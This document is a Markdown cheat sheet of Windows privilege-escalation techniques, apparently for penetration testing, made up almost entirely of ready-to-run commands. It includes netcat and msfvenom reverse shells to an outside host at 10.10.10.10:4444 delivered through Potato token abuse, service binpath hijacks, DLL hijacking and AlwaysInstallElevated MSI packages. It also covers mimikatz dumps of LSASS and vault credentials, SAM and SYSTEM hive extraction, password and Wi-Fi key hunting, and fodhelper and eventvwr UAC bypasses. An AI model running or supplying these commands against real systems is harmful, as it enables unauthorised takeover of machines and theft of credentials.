# Windows Privilege Escalation

## Initial Enumeration

```powershell
# Current user
whoami
whoami /priv
whoami /groups
net user %username%

# System info
systeminfo
hostname

# Network
ipconfig /all
netstat -ano
arp -a
route print

# Users and groups
net users
net localgroup
net localgroup administrators

# Running processes
tasklist /svc
wmic process list brief

# Services
sc query
wmic service get name,displayname,pathname,startmode

# Installed software
wmic product get name,version
```

## Automated Enumeration

```powershell
# WinPEAS
.\winPEAS.exe

# PowerUp
Import-Module .\PowerUp.ps1
Invoke-AllChecks

# Seatbelt
.\Seatbelt.exe -group=all

# SharpUp
.\SharpUp.exe
```

## Token Privileges

```powershell
# Check privileges
whoami /priv

# SeImpersonatePrivilege
# Use Potato attacks
.\JuicyPotato.exe -l 1337 -c "{CLSID}" -p c:\windows\system32\cmd.exe -a "/c c:\temp\nc.exe 10.10.10.10 4444 -e cmd.exe" -t *

# PrintSpoofer (Windows 10/Server 2016+)
.\PrintSpoofer.exe -i -c cmd

# GodPotato
.\GodPotato.exe -cmd "cmd /c whoami"

# SeBackupPrivilege
# Can read any file
robocopy /b C:\Users\Administrator\Desktop\ C:\temp\ secret.txt

# SeRestorePrivilege
# Can write to any file
```

## Unquoted Service Paths

```powershell
# Find unquoted paths
wmic service get name,displayname,pathname,startmode | findstr /i "auto" | findstr /i /v "c:\windows\\" | findstr /i /v """

# Example: C:\Program Files\My App\service.exe
# Can create: C:\Program.exe or C:\Program Files\My.exe

# Check write permissions
icacls "C:\Program Files\My App"

# Create malicious exe
msfvenom -p windows/x64/shell_reverse_tcp LHOST=10.10.10.10 LPORT=4444 -f exe > My.exe

# Restart service
sc stop servicename
sc start servicename
```

## Weak Service Permissions

```powershell
# Check service permissions
accesschk.exe -uwcqv "Everyone" * /accepteula
accesschk.exe -uwcqv "Users" * /accepteula
accesschk.exe -uwcqv "Authenticated Users" * /accepteula

# If SERVICE_CHANGE_CONFIG:
sc config servicename binpath= "C:\temp\nc.exe 10.10.10.10 4444 -e cmd.exe"
sc stop servicename
sc start servicename

# PowerUp
Invoke-ServiceAbuse -Name 'servicename'
```

## DLL Hijacking

```powershell
# Find missing DLLs
# Use Process Monitor to identify

# Common locations
C:\Windows\System32\
C:\Windows\
Application directory

# Create malicious DLL
msfvenom -p windows/x64/shell_reverse_tcp LHOST=10.10.10.10 LPORT=4444 -f dll > hijack.dll
```

## AlwaysInstallElevated

```powershell
# Check registry
reg query HKCU\SOFTWARE\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated
reg query HKLM\SOFTWARE\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated

# If both return 1:
msfvenom -p windows/x64/shell_reverse_tcp LHOST=10.10.10.10 LPORT=4444 -f msi > shell.msi
msiexec /quiet /qn /i shell.msi
```

## Scheduled Tasks

```powershell
# List scheduled tasks
schtasks /query /fo LIST /v

# Check for writable task binaries
# Check permissions on task binary
icacls "C:\path\to\task.exe"

# If writable, replace with malicious binary
```

## Registry Autoruns

```powershell
# Check autorun locations
reg query HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Run
reg query HKCU\SOFTWARE\Microsoft\Windows\CurrentVersion\Run
reg query HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\RunOnce

# Check write permissions
accesschk.exe /accepteula -wvu "C:\path\to\autorun.exe"

# Replace if writable
```

## Stored Credentials

```powershell
# Saved credentials
cmdkey /list

# Use saved creds
runas /savecred /user:admin cmd.exe

# SAM and SYSTEM (need admin)
reg save hklm\sam c:\temp\sam
reg save hklm\system c:\temp\system
# Extract with secretsdump.py

# LSASS dump
.\mimikatz.exe "privilege::debug" "sekurlsa::logonpasswords" exit

# Windows Credential Manager
.\mimikatz.exe "vault::cred" exit
```

## Password Hunting

```powershell
# Search files
findstr /si password *.txt *.ini *.config *.xml
dir /s *pass* == *cred* == *vnc* == *.config*

# Common locations
type C:\Windows\Panther\Unattend\Unattended.xml
type C:\Windows\Panther\Unattend.xml
type C:\Windows\System32\sysprep\sysprep.xml
type C:\Windows\System32\sysprep.inf

# IIS
type C:\inetpub\wwwroot\web.config
type C:\Windows\Microsoft.NET\Framework64\v4.0.30319\Config\web.config

# PowerShell history
type %userprofile%\AppData\Roaming\Microsoft\Windows\PowerShell\PSReadline\ConsoleHost_history.txt
cat (Get-PSReadlineOption).HistorySavePath

# WiFi passwords
netsh wlan show profiles
netsh wlan show profile name="SSID" key=clear
```

## UAC Bypass

```powershell
# Check UAC level
reg query HKLM\Software\Microsoft\Windows\CurrentVersion\Policies\System

# fodhelper bypass
REG ADD HKCU\Software\Classes\ms-settings\Shell\Open\command /d "cmd.exe" /f
REG ADD HKCU\Software\Classes\ms-settings\Shell\Open\command /v "DelegateExecute" /f
fodhelper.exe

# eventvwr bypass
REG ADD HKCU\Software\Classes\mscfile\shell\open\command /d "cmd.exe" /f
eventvwr.exe
```

## Kernel Exploits

```powershell
# Check version
systeminfo | findstr /B /C:"OS Name" /C:"OS Version"

# Common exploits
# MS16-032 (Secondary Logon Handle)
# MS17-010 (EternalBlue)
# CVE-2020-0796 (SMBGhost)
# PrintNightmare

# windows-exploit-suggester
python windows-exploit-suggester.py --database 2024-01-01-mssb.xls --systeminfo systeminfo.txt
```

## Quick Wins Checklist

- [ ] Check `whoami /priv` for tokens
- [ ] Unquoted service paths
- [ ] Weak service permissions
- [ ] AlwaysInstallElevated
- [ ] Stored credentials (`cmdkey /list`)
- [ ] Password files and configs
- [ ] PowerShell history
- [ ] Scheduled tasks
- [ ] Kernel exploits

---

*Last updated: 2026-02-09*
